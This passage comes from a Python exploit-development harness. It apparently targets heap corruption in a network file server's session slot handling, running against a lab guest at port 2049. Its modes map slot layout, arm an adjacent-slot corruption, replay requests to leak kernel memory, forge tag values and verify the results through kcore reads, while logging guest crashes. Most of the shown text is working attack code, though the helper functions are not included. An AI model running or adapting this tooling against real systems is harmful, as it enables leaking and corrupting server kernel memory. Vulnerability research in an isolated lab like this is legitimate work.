        (free_first if kind in ("free_chunk", "unreadable") else live).append(rec)
    order = free_first + live
    L("[blind] %d writers, %d free/unreadable succ, %d live foreign succ"
      % (len(order), len(free_first), len(live)))
    for w, t_addr, kind in order:
        before, _ = class_of(lab, t_addr, gb)
        raw0 = lab.kc.read(t_addr, SLOT) if kind != "unreadable" else b""
        st1, st2 = arm(ch, s, w)
        hits = []
        for k in range(s.n):
            if k == w:
                continue
            for q in (MARKSEQ, 0):
                st, blob, ln = replay(ch, s, k, q)
                if st == REPLAY_CACHE and blob is not None:
                    hits.append(k)
                    break
        ds = untag(ch, s, w)
        kind2, raw1 = class_of(lab, t_addr, gb)
        nd = (sum(1 for i in range(min(len(raw0), len(raw1 or b"")))
                  if raw0[i] != raw1[i]) if raw0 and raw1 else None)
        h = lab.health("blind w=%d" % w)
        dsseq = P.read_slot(lab.kc, t_addr)["seqid"] if kind2 != "unreadable" else None
        if dsseq is not None:
            s.seq[w] = (s.seq[w] or 0) + 1
        out["arms"].append(dict(w=w, succ_off=hx(t_addr & 0xFFF), before=kind,
                                after=kind2, st=(st1, st2), hits=hits,
                                disarm=ds, nbytes_changed=nd,
                                health_ok=h.get("ok"), health_st=h.get("st")))
        L("[blind] w=%2d succ=%s->%s st=%s hits=%s disarm=%s dbytes=%s health=%s"
          % (w, before, kind2, (st1, st2), hits, ds, nd, h.get("ok")))
        _save(a, out)
        if not h.get("ok"):
            L("[blind] guest unhealthy after w=%d -> stop" % w)
            break
    out["health"] = lab.health("blind-end")
    out["oops"] = lab.oops()
    return out


# ------------------------------------------------------------------ geom
def geom_of(m):
    """per-page offset maps + adjacency statistics of one session's slots"""
    by = {x["addr"]: x for x in m}
    pages = collections.defaultdict(list)
    for x in m:
        pages[x["page"]].append(x)
    out = []
    for p, xs in sorted(pages.items()):
        offs = sorted(x["off"] for x in xs)
        adj = [x["i"] for x in xs
               if by.get(x["addr"] + SLOT) is not None]
        out.append(dict(page=hx(p), n=len(xs), offs=[hx(o) for o in offs],
                        adj_writers=len(adj),
                        idx=sorted(x["i"] for x in xs)))
    pairs = []
    for x in sorted(m, key=lambda y: y["addr"]):
        y = by.get(x["addr"] + SLOT)
        if y:
            pairs.append((x["i"], y["i"]))
    return dict(pages=out, n_adj_pairs=len(pairs),
                in_session_succ=sum(1 for x in m
                                    if by.get(x["addr"] + SLOT) is not None),
                pairs=pairs)


def mode_geom(a):
    lab = Lab(a)
    out = dict(sessions=[])
    for i in range(a.n):
        s, sess, m = lab.veh(a.slots)
        g = geom_of(m)
        g.update(i=i, sid=s.sid.hex(), n=a.slots,
                 anchor=bool(anchor_plan(m, 3)),
                 n_avail=(anchor_plan(m, 3) or {}).get("n_avail"))
        out["sessions"].append(g)
        L("[geom %02d] n=%d pages=%d adj_pairs=%d(%s) anchor3=%s avail=%s"
          % (i, a.slots, len(g["pages"]), g["n_adj_pairs"],
             [(p["n"], p["offs"][:5]) for p in g["pages"]][:3],
             g["anchor"], g["n_avail"]))
        _save(a, out)
        lab.ch.destroy(s.sid)
    return out


# ------------------------------------------------------------------ probe
def mode_probe(a):
    """one arm + one forge, everything dumped (layout ground truth)"""
    lab = Lab(a)
    out = {}
    s, sess, m = lab.veh(a.slots)
    out["session"] = dict(sid=s.sid.hex(), sess=hx(sess), n=s.n)
    out["slots"] = [sv(x) for x in m]
    out["gi_state"] = [(x["i"], hx(x["gi"]),) + gi_state(lab.kc, x["gi"])
                       for x in m]
    out["pages"] = {hx(p): c for p, c in
                    collections.Counter(x["page"] for x in m).items()}
    an = anchor_plan(m, 3)
    out["anchor"] = None if not an else dict(
        d=an["w"]["i"], d_off=hx(an["w"]["off"]), t=an["t"]["i"],
        t_off=hx(an["t"]["off"]), t_addr=hx(an["t"]["addr"]),
        pairs=[(p[0]["i"], p[1]["i"]) for p in an["pairs"]], n_avail=an["n_avail"])
    if not an:
        return out
    d, t = an["w"], an["t"]
    st1, st2 = arm(lab.ch, s, d["i"])
    out["arm"] = dict(st1=st1, st2=st2, slot=sv(P.read_slot(lab.kc, t["addr"])))
    out["arm"]["raw"] = P.read_slot(lab.kc, t["addr"])["raw"].hex()
    st, blob, ln = replay(lab.ch, s, t["i"], P.read_slot(lab.kc, t["addr"])["seqid"])
    out["window"] = dict(status=st, len=ln, blob=blob is not None)
    if blob:
        off = blob_off(t["addr"], an["pairs"][0][1]["addr"])
        out["window"]["view0"] = dict(off=hx(off),
                                      blob_head=blob[:0x60].hex(),
                                      leak=RK.chunk_view(blob, off))
        # kcore of the same bytes (proves blob == kcore at t+0x47)
        kcw = lab.kc.read(t["addr"] + 0x47, DATALEN)
        out["window"]["ndiff_vs_kcore"] = sum(1 for i in range(min(len(blob),
                                                                   len(kcw)))
                                              if blob[i] != kcw[i])
        src, dst = an["pairs"][0]
        stf = st_seq(lab.ch, s, src["i"], W.Ch.forge_tag(0xdeadbeef00, uid=UID_FORGE), 1)
        st2b, blob2, _ = replay(lab.ch, s, t["i"], P.read_slot(lab.kc, t["addr"])["seqid"])
        lv = leak_view(blob2, off) if blob2 else None
        out["forge"] = dict(st=stf, leak=lv,
                            kc=sv(P.read_slot(lab.kc, dst["addr"])))
    ds = untag(lab.ch, s, d["i"])
    post = P.read_slot(lab.kc, t["addr"])
    out["disarm"] = dict(st=ds, slot=sv(post), raw=post["raw"].hex())
    out["clean"] = veh_clean(lab, [P.read_slot(lab.kc, y["addr"]) for y in m])
    return out


# ------------------------------------------------------------------ common
def _save(a, out):
    if not a.json:
        return
    try:
        with open(a.json, "w") as fh:
            json.dump(out, fh, indent=1, default=_js)
    except OSError as exc:
        L("[!] could not write %s: %r" % (a.json, exc))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("mode", choices=("probe", "geom", "diff", "ctl", "blind",
                                     "m1", "m2", "m3", "m4", "m4probe", "m5"))
    ap.add_argument("--host", default="10.0.3.50")
    ap.add_argument("--port", type=int, default=2049)
    ap.add_argument("--n", type=int, default=10)
    ap.add_argument("--slots", type=int, default=42)
    ap.add_argument("--variant", default="a")
    ap.add_argument("--keepalive", type=int, default=1)
    ap.add_argument("--blind", type=int, default=0)
    ap.add_argument("--hunt", type=int, default=96)
    ap.add_argument("--json", default="experiments/veh2_delve.json")
    a = ap.parse_args()
    fn = dict(probe=mode_probe, geom=mode_geom, diff=mode_diff,
              ctl=mode_ctl, blind=mode_blind, m1=mode_m1, m2=mode_m2, m3=mode_m3, m4=mode_m4,
              m4probe=mode_m4probe, m5=mode_m5)[a.mode]
    out = fn(a)
    out["_log"] = LOG[-40:]
    _save(a, out)
    L("[done] %s" % a.mode)
    return 0


if __name__ == "__main__":
    sys.exit(main())
